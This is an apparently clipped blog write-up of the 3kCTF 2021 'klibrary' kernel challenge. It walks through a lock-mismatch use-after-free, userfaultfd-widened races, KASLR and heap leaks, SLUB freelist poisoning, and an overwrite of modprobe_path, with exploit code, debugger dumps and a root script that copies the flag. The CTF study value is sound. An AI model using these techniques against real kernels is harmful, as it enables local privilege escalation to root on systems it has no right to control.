---
title: klibrary - 3kCTF 2021
source: https://kiperz.dev/kernel/klibrary/
source_host: kiperz.dev
clip_date: 2026-12-30T20:19:43+08:00
trace_id: e2ece0b0-1134-4099-91b1-85634334e983
content_hash: 28b16df7e9812629b22a2a60f0b9dc6b6fb5c3b819de5796164e4e1a3f483ca9
status: synced
tags:
  - 内核
  - CTF
series: null
feed_source: kiperZ·Android/内核
ai_summary: klibrary 利用两个互不互斥的互斥锁造成 UAF，借 userfaultfd 三次竞态实现 KASLR/堆泄漏与 freelist 投毒，最终改写 modprobe_path 提权。
ai_summary_style: key-points
images_status:
  total: 6
  succeeded: 6
  failed_urls: []
notion_page_id: 44675244-d011-817d-81af-c742e5f29957
ioc: null
---

> 💡 **AI 总结（key-points）**
>
> klibrary 利用两个互不互斥的互斥锁造成 UAF，借 userfaultfd 三次竞态实现 KASLR/堆泄漏与 freelist 投毒，最终改写 modprobe_path 提权。
> 
> - **漏洞根因：** REMOVE_ALL 使用 remove_all_lock，其余 ioctl 使用 ioctl_lock；两锁不互斥，可在 ADD_DESC/GET_DESC 持 book 指针时释放对象，userfaultfd 阻塞拷贝以放大窗口。
> - **三次竞态：** 释放槽后喷 tty_struct，从 +0x210 的 do_tty_hangup 泄漏内核基址；空槽从 +0x200 的 SLUB freelist 指针泄漏堆地址；ADD_DESC 阻塞期间将 freelist 写为 heap-0x20。
> - **重叠与伪造：** heap-0x20 使 b1 的 index/next/prev 落入 b0 描述区，可由 set_description(0) 控制 b1->next；伪造书目地址取 modprobe_path+8-0x300，因索引字段读到 "dprobe\0\0"。
> - **提权：** 先读再改 modprobe_path 末 8 字节为 /tmp/x\0\0，触发未知格式文件执行 modprobe，脚本复制 /flag.txt 并 chmod；进程退出释放损坏链表会 panic，故打印后 getchar 停留。
> - **验证/限制：** 本地 72 次全新启动均成功；依赖未加固 SLUB、非特权 userfaultfd 及固定偏移，直接由 init 启动时堆泄漏假设可能失效。

## Introduction

klibrary is a Linux kernel challenge from 3kCTF 2021, written by MaherAzzouzi. I solved it on pwn.college. The module keeps a linked list of books in the kernel. You can add a book, remove it, write its description and read it back. The goal is to read a root-owned flag from a uid 1000 shell.

The bug is a lock that does not protect what it should. Every ioctl takes one mutex, except “remove all”, which takes another. It can free a book while another thread is in the middle of copying its description. `userfaultfd` holds that copy open for as long as needed.

The exploit wins the race three times: for the kernel base, for a heap address, and for a corrupted freelist. The last one makes two books overlap, which gives control over a `next` pointer. Most of the difficulty is then in one question: [where should that pointer go?](#choosing-next)

The claims below come from the module source, the challenge `vmlinux`, a debugger attached to a local VM, and repeated runs of the exploit. What I only reasoned from the source is marked as such.

## The target

| Property | Value | Why it matters |
| --- | --- | --- |
| Kernel | `5.9.10`, x86_64, gcc 9.3.0 | A `vmlinux` with symbols is provided. |
| Module | `library.ko`, source provided, `/dev/library` mode 0666 | Any user can issue the ioctls. |
| CPUs | `-smp 2`, but the `vermagic` has no `SMP` | The kernel uses one CPU. All threads share one slab freelist. |
| KASLR | on  | A leak is needed. |
| SMEP, SMAP, KPTI | on  | No effect here, the exploit only touches data. |
| SLUB freelist | neither hardened nor randomised | They can be leaked and forged directly. |
| `userfaultfd` | `unprivileged_userfaultfd` is 1 | uid 1000 can block a kernel access on a page fault. |
| Panic policy | `oops=panic panic=-1` | One bad access costs the whole VM. |
| Flag | `/flag.txt`, mode 0600, owned by root | The shell runs as uid 1000. |

## The module

A book is a description followed by three fields:

```c
struct Book
{
    char book_description[0x300];   /* 0x000 */
    unsigned long index;            /* 0x300 */
    struct Book *next;              /* 0x308 */
    struct Book *prev;              /* 0x310 */
};                                  /* 0x318 -> kmalloc-1024 */
```

The books form a doubly linked list that starts at the global `root`. There are five ioctls:

| cmd | name | what it does | mutex |
| --- | --- | --- | --- |
| `0x3000` | ADD | `kzalloc` a book, append it to the list | `ioctl_lock` |
| `0x3001` | REMOVE | unlink and free one book | `ioctl_lock` |
| `0x3002` | REMOVE_ALL | free every book, set `root` to NULL | `remove_all_lock` |
| `0x3003` | ADD_DESC | find a book by index, `copy_from_user` 0x300 bytes into it | `ioctl_lock` |
| `0x3004` | GET_DESC | find a book by index, `copy_to_user` 0x300 bytes out of it | `ioctl_lock` |

The lookup is a plain walk of the list, and it matters later:

```c
for (; book != NULL && book->index != request.index; book = book->next)
    ;
```

One practical detail: the ioctl handler returns 0 in nearly every case, even when the book is not found. The only way to see a failed GET_DESC is to fill the buffer first and check whether it changed.

## The bug

The last column of the table is the bug:

```c
if (cmd == CMD_REMOVE_ALL)
{
    mutex_lock(&remove_all_lock);
    remove_all();
    mutex_unlock(&remove_all_lock);
}
else
{
    mutex_lock(&ioctl_lock);
    switch (cmd) { /* ADD, REMOVE, ADD_DESC, GET_DESC */ }
    mutex_unlock(&ioctl_lock);
}
```

Two different mutexes do not exclude each other. `remove_all()` can run while another thread is inside ADD_DESC or GET_DESC, with a `book` pointer already in hand. The book is freed, and the copy goes on.

Without help the window is tiny. But both copies touch a user buffer, and the exploit chooses that buffer. If it sits on a page registered with `userfaultfd` that is not present yet, the kernel faults inside the copy and sleeps. It stays there until a handler thread supplies the page with `UFFDIO_COPY`.

![Thread A sleeps inside a copy while holding ioctl\_lock; REMOVE\_ALL takes remove\_all\_lock instead, frees the book, and thread A resumes on the same pointer](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4e92d4de514b7da9.svg)

This also limits what the handler may do. The blocked thread still holds `ioctl_lock`, so any other book ioctl from the handler would wait forever. REMOVE_ALL is the only one available. To put something else in the freed slot, the handler has to use other parts of the kernel.

All three races share this skeleton:

```c
add_book(i);
int uffd = setup_uffd(&map);                 /* one watched page */
handler_done = 0;
pthread_create(&th, NULL, handler, &uffd);

get_description(i, map);                     /* or set_description: blocks */

while (!handler_done) sched_yield();
```

## Race 1: the kernel base

GET_DESC copies 0x300 bytes from the slot to userland. If the slot holds a kernel object by the time the copy resumes, we read that object.

`struct tty_struct` is a good fit. It is 0x278 bytes in this build, so it also lives in kmalloc-1024, and opening `/dev/ptmx` allocates it. The handler frees the book, then opens `/dev/ptmx` 0x20 times:

```c
remove_all();
spray_tty_struct(fds, 0x20);
```

At `+0x210`, the structure holds `hangup_work.func`, a pointer to the function `do_tty_hangup`. The symbol is at `0xffffffff8114fc00` in `vmlinux`, so:

```c
kbase = *(u64 *) (map + 0x210) - 0x14fc00;
```

## Race 2: a heap address

The second race is the same, but the handler puts nothing in the slot. The copy reads a **free** slot.

SLUB keeps its list of free slots inside the slots themselves: each one stores the address of the next. Since Linux 5.7 this pointer is near the middle of the slot, at `+0x200` for kmalloc-1024. The kernel has no freelist hardening, so it is a plain address.

The next free slot is the neighbour, 0x400 bytes further, so the address of our own slot follows:

```c
heap = *(u64 *) (map + 0x200) - 0x400;
```

![The same slot holding a tty\_struct, then left free: GET\_DESC reads 0x300 bytes, which covers do\_tty\_hangup at 0x210 in the first case and the freelist pointer at 0x200 in the second (not to scale)](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/41d2995e4dcacb11.svg)

The assumption that the next free slot is the neighbour depends on the state of the cache. It held on every run started from the challenge shell. When I started the exploit straight from the init script instead, the slot was the last one of its freelist and the leak was NULL.

From here on, `heap` is the address of our slot. The allocator gives back the last freed slot first, so the next book lands on it again.

## Race 3: poisoning the freelist

The third race uses ADD_DESC, which writes. While the kernel is blocked in `copy_from_user`, the handler frees the book. The page it then supplies is written into a free slot, over the freelist pointer:

```c
u64 fake_ptr = heap - 0x20;
memcpy(src + 0x200, &fake_ptr, 8);           /* src is the UFFDIO_COPY source */
```

The freelist now says that the slot after `heap` is `heap - 0x20`. Nothing checks it. The next two allocations are ours:

```c
add_book(0);                                 /* b0 = heap        */

u64 ptr = heap + 0x400;
memcpy(buff + 0x1e0, &ptr, 8);
set_description(0, buff);                    /* repair the freelist */

add_book(1);                                 /* b1 = heap - 0x20 */
```

The middle step is housekeeping. When the allocator hands out `heap - 0x20`, it reads the next free pointer at `heap - 0x20 + 0x200`, which is `heap + 0x1e0`. That address is inside the description of `b0`, so we can write the real next slot there and the list goes on as before.

![The kmalloc-1024 freelist in four steps: after the free, poisoned by the stale write, repaired through b0 so that the fake slot points to heap + 0x400, then after add\_book(1) returns heap - 0x20](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/5e10985c10cfa11f.svg)

### Why heap - 0x20

The two books are now 0x20 bytes apart, nearly on top of each other. What matters about the shift is where the fields of `b1` land:

| Field | Address | Inside the description of `b0`? |
| --- | --- | --- |
| `b1->index` | `heap + 0x2e0` | yes, at offset `0x2e0` |
| `b1->next` | `heap + 0x2e8` | yes, at offset `0x2e8` |
| `b1->prev` | `heap + 0x2f0` | yes, at offset `0x2f0` |
| `b0->index` | `heap + 0x300` | no, just after it |

A call to `set_description(0, ...)` rewrites all three fields of `b1`.

My first attempt used `heap - 0x10`, and `b0` seemed to vanish from the list. With that shift, `b1->prev` is at `heap + 0x300`, exactly over `b0->index`. When `add_book(1)` stores `b1->prev = b0`, the index of `b0` becomes a heap address, and a lookup of index 0 finds nothing. With 0x20, no field of `b1` reaches it.

`kzalloc` also has a side effect. Allocating `b1` clears 0x400 bytes from `heap - 0x20`, which includes `index`, `next` and `prev` of `b0`. This does no harm: the index of `b0` was already 0, and `add_book()` sets `b0->next = b1` after the clear.

![b0 and b1 on the same address axis, 0x20 bytes apart: the three fields of b1 fall inside the description of b0, and b0’s own index stays out of reach](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9520ae21277e6927.svg)

The debugger shows this state, just after `add_book(1)`, with `heap = 0xffff974e071a6000`:

```fallback
b0 index, next:   0xffff974e071a6300:  0x0000000000000000  0xffff974e071a5fe0
b1 index, next:   0xffff974e071a62e0:  0x0000000000000001  0x0000000000000000
b1 prev:          0xffff974e071a62f0:  0xffff974e071a6000
```

`b0->next` is `heap - 0x20`. The driver itself has linked the misaligned book into its list.

## Choosing next

We control `b1->next`. The driver follows it like any other link, so whatever address `X` we put there is treated as a third book. This is an arbitrary read and write:

-   GET_DESC reads `[X, X + 0x300)`.
-   ADD_DESC writes `[X, X + 0x300)`.

The target is `modprobe_path`, the path of a program that the kernel starts as root. Call its address `mp`; it is `kbase + 0x837d00`. The obvious choice is `X = mp`, so that the description sits right on the string. The exploit uses this instead:

```c
u64 next = mp + 8 - 0x300;
```

Here is why.

### The driver has to recognise the book

The driver does not simply use `X`. It first compares the index we ask for with the one stored in the book:

```c
book->index != request.index       /* reads *(u64 *)(X + 0x300) */
```

There is no real book at `X`, so the “index” is whatever 8 bytes the kernel happens to have at `X + 0x300`. We have to pass the same value in the ioctl. If we do not know it, the lookup fails, and the walk continues through `X + 0x308` as if it were a `next` pointer.

This rules out `X = mp` as a safe choice. The index would be at `mp + 0x300`, which in this `vmlinux` is inside `runqueues`, the scheduler’s own data. That is not a value to rely on, and there is a better place to look.

### Two constraints that meet

`X` must satisfy both of these:

1.  **The window covers the start of the string.** The new path, `/tmp/x` and its NUL, takes 7 bytes. So `mp` to `mp + 7` must be inside `[X, X + 0x300)`.
2.  **The 8 bytes right after the window are known and unique.** They are the index. No earlier book in the list may have the same one, or the lookup stops there.

The index begins exactly where the window ends. So the question becomes: is there a known value just after the start of `modprobe_path`? There is, and it is the rest of the string. `modprobe_path` contains `/sbin/modprobe` at every boot. KASLR changes its address, not its content:

```fallback
pwndbg> x/6gx 0xffffffff92e00000 + 0x837d00
0xffffffff93637d00:     0x6f6d2f6e6962732f      0x000065626f727064
0xffffffff93637d10:     0x0000000000000000      0x0000000000000000
0xffffffff93637d20:     0x0000000000000000      0x0000000000000000
```

Say the index is at `mp + k`. Then `X = mp + k - 0x300`, and the window ends at `mp + k`. In other words, **`k` is also the number of bytes of `modprobe_path` we can write.** The three quadwords above give three candidates:

| `k` | `X` | Index at `X + 0x300` | Writable bytes of the path | Result |
| --- | --- | --- | --- | --- |
| `0` | `mp - 0x300` | `/sbin/mo` | 0   | The window stops just before the string. |
| **`8`** | **`mp + 8 - 0x300`** | **`dprobe\0\0`** | **8** | **Known, unique, and 7 bytes fit.** |
| `16` | `mp + 0x10 - 0x300` | `0` | 16  | `b0` already has index 0, so the lookup returns `b0`. |

![Three positions of the fake book over modprobe\_path: with k = 0 the window misses the string, with k = 16 the index is 0 and collides with b0, with k = 8 the window covers /sbin/mo and the index is dprobe](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d1f89de8f3d7c7cf.svg)

My first plan was `k = 0`, since the start of the string looks like the natural marker. The index would be known, but the write would end one byte before `modprobe_path`.

With `k = 8`, the string does two jobs. Its first half, `/sbin/mo`, is what we overwrite. Its second half, `dprobe\0\0`, identifies the fake book. Read as a little-endian integer, that is the index to pass:

```c
#define MAGIC_INDEX 0x000065626f727064ULL    /* "dprobe\0\0" */
```

The expression can be read piece by piece:

-   `mp + 8` is where the known value is, so it must be the address of `index`.
-   `- 0x300` goes from the `index` field back to the start of the `struct Book`.

Seen from the fake book, `modprobe_path` starts at `mp - X = 0x300 - 8 = 0x2f8`. It is the last 8 bytes of the description.

This choice has two more advantages. The index is outside the window, so writing the path does not change it, and the same fake book can be used again. And its `next` field is at `mp + 0x10`, which is 0: the list ends cleanly after the fake book.

`k = 8` is not the only solution. The arithmetic allows any `k` from 7 to 13, as those positions leave enough room and still read a non-zero part of the string. 8 is simply the aligned one. I did not test the others.

### Forging b1

The new fields go through the description of `b0`:

```c
u64 index = 0x1337;
u64 next  = (kbase + MODPROBE_OFF + 8) - 0x300;
u64 prev  = heap;

memcpy(buff + 0x2e0, &index, 8);
memcpy(buff + 0x2e8, &next, 8);
memcpy(buff + 0x2f0, &prev, 8);
set_description(0, buff);
```

`0x1337` only has to differ from the two other indexes. `prev` is not read by the lookup. The list is now `b0`, `b1`, then the fake book, and the debugger agrees:

```fallback
b1 index, next:   0xffff974e071a62e0:  0x0000000000001337  0xffffffffb6c37a08
modprobe_path:    0xffffffffb6c37d00:  0x6f6d2f6e6962732f  0x000065626f727064
```

`0xffffffffb6c37a08` is `0xffffffffb6c37d00 + 8 - 0x300`.

## Writing modprobe_path

ADD_DESC always writes 0x300 bytes, and we want to change 8 of them. The other 0x2f8 are live kernel data. According to the symbols, the window holds the end of `user_table`, `set_root`, three rate-limit states, and an array named `envp`, 0x80 bytes before `modprobe_path`. That last one is the environment given to the modprobe program, so filling it with junk would likely break the very step we depend on.

So the exploit reads first, changes the last 8 bytes, and writes everything back:

```c
get_description(MAGIC_INDEX, buff);
memcpy(buff + 0x2f8, "/tmp/x\x00\x00", 8);
set_description(MAGIC_INDEX, buff);
```

The read also works as a checkpoint. If `/sbin/mo` appears at `buff + 0x2f8`, the leak, the overlap and the fake book are all correct, and nothing in the kernel has been modified yet.

`modprobe_path` now contains `/tmp/x\0\0dprobe`. The kernel stops at the first NUL.

## From modprobe_path to root

`/tmp/x` is a script:

```bash
#!/bin/sh
cp /flag.txt /tmp/flag
chmod 777 /tmp/flag
```

The exploit then runs a file made of four `0xff` bytes. No binary format matches, so the kernel asks for a module that could handle it, and for that it starts the program named in `modprobe_path`, as root. The `execve` itself still fails, which is expected. The script has run by then.

![The full chain: three races give the kernel base, the heap address and a poisoned freelist; overlapping books give a forged next pointer, then a read-modify-write of modprobe\_path and a root script](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0bee4fe7baaeea2a.svg)

### Print the flag before leaving

When the process exits, its file descriptor is closed, and the driver’s `release` handler calls `remove_all()`. It walks our corrupted list and reaches `kfree(heap - 0x20)`. In the crash I looked at, `heap` was page-aligned, so that address was in the previous page, which did not belong to a slab:

```fallback
RIP: 0010:kfree+0x145/0x1a0
RDI: ffff9530c71a1fe0
 remove_all+0x20/0x40 [library]
 library_release+0x19/0x1d [library]
```

With `oops=panic`, the VM dies. The exploit does not avoid this. It prints the flag first, then waits on `getchar()` to keep the descriptor open.

## The exploit

The handler serves the three races in turn. Error handling is left out:

```c
static void *handler(void *arg)
{
    int uffd = *(int *)arg;
    struct uffd_msg msg;

    read(uffd, &msg, sizeof msg);            /* the kernel is now blocked */

    remove_all();                            /* free the book it is using */

    if (stage == 0)
    {
        int fds[0x20];
        spray_tty_struct(fds, 0x20);         /* race 1 only */
    }
    stage++;

    char *src = mmap(NULL, page_size, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    u64 fake_ptr = heap - 0x20;
    memcpy(src + 0x200, &fake_ptr, 8);       /* only matters in race 3 */

    struct uffdio_copy copy = {
        .dst = msg.arg.pagefault.address
               & ~((unsigned long long)page_size - 1),
        .src = (unsigned long)src,
        .len = page_size,
    };
    ioctl(uffd, UFFDIO_COPY, &copy);         /* the kernel resumes */

    munmap(src, page_size);
    handler_done = 1;
    return NULL;
}
```

The forged pointer is in the page for all three races, but it only counts in the third. In the first two the kernel writes to our page, and overwrites it.

`main()` runs the chain in order:

```c
leak_kaslr();                                /* race 1 */
leak_heap();                                 /* race 2 */
corrupt_free_list();                         /* race 3, then b0 */
add_book(1);                                 /* b1 = heap - 0x20 */

/* forge b1 through b0 */
set_description(0, buff);

/* read, modify, write */
get_description(MAGIC_INDEX, buff);
memcpy(buff + 0x2f8, "/tmp/x\x00\x00", 8);
set_description(MAGIC_INDEX, buff);

write_payload("/flag.txt");
trigger_modprobe();

/* read and print /tmp/flag, then stay alive */
getchar();
```

### A flag that was never reset

An earlier version forgot `handler_done = 0` before each race. The variable stayed at 1 after the first one, so the main thread no longer waited for the handler. Three boots out of 54 ended in a panic in `fixup_bad_iret`, after a successful read of `modprobe_path`. With the reset, I saw no such crash again. I did not find the exact cause of the panic, only that this change removes it.

`pthread_join()` looks like the cleaner fix, but it does not work here: glibc aborts with `The futex facility returned an unexpected error code`.

## Run evidence

A local run, from the uid 1000 shell. The local flag is a placeholder:

```fallback
~ $ id; cat /flag.txt; /exploit
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
cat: can't open '/flag.txt': Permission denied
[*] Kernel base =  = 0xffffffff9e800000
[*] Heap = 0xffffa17d471a6000
[*] Modprobe path = 0xffffffff9f037d00
3k{root_the_machine_remotely_for_the_real_flag}
```

I ran the final exploit on 72 fresh local boots. It printed the flag on every one.

The real flag comes from pwn.college’s instance of the challenge:

```fallback
~ $ /exploit
[*] Kernel base =  = 0xffffffff92800000
[*] Heap = 0xffff9b5dc71a8000
[*] Modprobe path = 0xffffffff93037d00
pwn.college{...}
```

## Limits

-   The VM panics when the exploit exits. A cleaner version would repair the list first.
-   The heap leak assumes that the next free slot is the neighbour. This depends on what was allocated before. It held from the challenge shell, and failed when the exploit was started directly by init.
-   I did not test whether repairing the freelist through `b0` is needed. Without it, that word would be 0, which SLUB reads as the end of the list.
-   The offsets of `do_tty_hangup` and `modprobe_path` are only valid for this build.
-   The approach needs unprivileged `userfaultfd` that catches faults from the kernel. Later kernels restrict it by default.

## Wrap-up

-   Two mutexes around the same data protect nothing. REMOVE_ALL needed `ioctl_lock`, not a lock of its own.
-   One use-after-free gives different results depending on what is in the slot: a kernel object leaks the base, an empty slot leaks the heap, and a write to an empty slot corrupts the allocator.
-   When forging an overlap, check both directions. `heap - 0x10` gave control over `b1`, and broke `b0`.
-   A fake object has to pass the checks made on a real one. Here the only check is the index, so the address was chosen backwards: find a known value near the target, then place the structure around it.
-   The target can supply that value itself. Half of `/sbin/modprobe` was enough to identify the book, and the other half was enough to hold the new path.
